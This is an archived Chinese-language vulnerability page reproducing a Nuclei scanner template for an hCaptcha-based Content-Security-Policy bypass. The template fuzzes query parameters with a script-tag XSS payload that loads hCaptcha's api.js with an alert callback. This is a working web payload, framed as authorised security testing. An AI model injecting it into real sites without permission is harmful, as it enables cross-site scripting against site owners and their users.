---
title: 'hcaptcha-js-csp-bypass: Content-Security-Policy Bypass - hCaptcha JS'
cve: ''
severity: 中危
type: ''
vendor: ''
product: hcaptcha-js-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hcaptcha-js-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/HCorxWOPftUvXU3WgeLN6e4i2HsQK0OYBKxqaOg33u63JtN4OY807QAe7FL3YvyHiHN9m5QirGxeiHwG0VUQlF-faTtzvgI3iCpskMJURAt7s23nIA
references:
- https://docs.hcaptcha.com/
- https://github.com/chanios/js-hcaptcha-bypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://stackoverflow.com/questions/75867831/hcaptcha-with-nodejs-and-react-not-working-csp
- https://www.youtube.com/watch?v=zTxITHhAqP0
- https://github.com/hCaptcha/hcaptcha-loader
- https://cspbypass.com/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://github.com/CanardMandarin/csp-bypass
---

# hcaptcha-js-csp-bypass: Content-Security-Policy Bypass - hCaptcha JS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HCorxWOPftUvXU3WgeLN6e4i2HsQK0OYBKxqaOg33u63JtN4OY807QAe7FL3YvyHiHN9m5QirGxeiHwG0VUQlF-faTtzvgI3iCpskMJURAt7s23nIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：hcaptcha-js-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: hcaptcha-js-csp-bypass

info:
  name: Content-Security-Policy Bypass - hCaptcha JS
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,hcaptcha-js,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "hcaptcha.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: hcaptcha_js_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://js.hcaptcha.com/1/api.js?onload=alert&render=explicit"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "hcaptcha_js_csp_xss == true"
# digest: 4b0a00483046022100e37561b5718f36879dab66418942ecc502f6e98cfaad80644625c1106b2fa22c022100af3f5d2a8c6a0b43b4de64bf7c7555cd719fca976eaac7269c83afac43451293:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hcaptcha-js-csp-bypass-content-security-policy-bypass-hcaptcha-js.yaml`](../../pocs/2025/2025_hcaptcha-js-csp-bypass-content-security-policy-bypass-hcaptcha-js.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/hcaptcha-js-csp-bypass.yaml
- https://docs.hcaptcha.com/
- https://github.com/chanios/js-hcaptcha-bypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://stackoverflow.com/questions/75867831/hcaptcha-with-nodejs-and-react-not-working-csp
- https://www.youtube.com/watch?v=zTxITHhAqP0
- https://github.com/hCaptcha/hcaptcha-loader
- https://cspbypass.com/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://github.com/CanardMandarin/csp-bypass
